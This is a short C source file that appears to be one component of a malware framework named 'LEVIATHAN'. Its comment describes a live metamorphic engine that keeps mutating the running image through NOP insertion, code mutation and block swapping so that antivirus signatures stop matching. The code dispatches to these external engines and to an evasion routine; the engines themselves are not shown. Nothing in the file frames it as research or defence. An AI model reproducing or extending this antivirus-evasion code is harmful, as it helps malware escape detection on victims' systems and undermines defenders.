/*
 * LEVIATHAN — MORPH (Tier 13, Special)
 * Live metamorphic re-compiler. Cycles the advanced polymorphic
 * engine through a three-phase rotation (NOP insertion, mutation,
 * block swapping) so the running image drifts continuously and the AV
 * signature it was filed under yesterday no longer matches today.
 *
 * A different phase runs per tick to amortize the cost.
 */

#include "../include/roles.h"

extern void ad_nop_inserter(void);
extern void ad_mutation_engine(void);
extern void ad_block_swapper(void);

static u32 g_morph_phase;

void lv_role_morph(void) {
    switch (g_morph_phase % 3) {
        case 0: ad_nop_inserter();     break;
        case 1: ad_mutation_engine();  break;
        case 2: ad_block_swapper();    break;
    }
    g_morph_phase++;

    lv_evade_metamorphic_run();
}
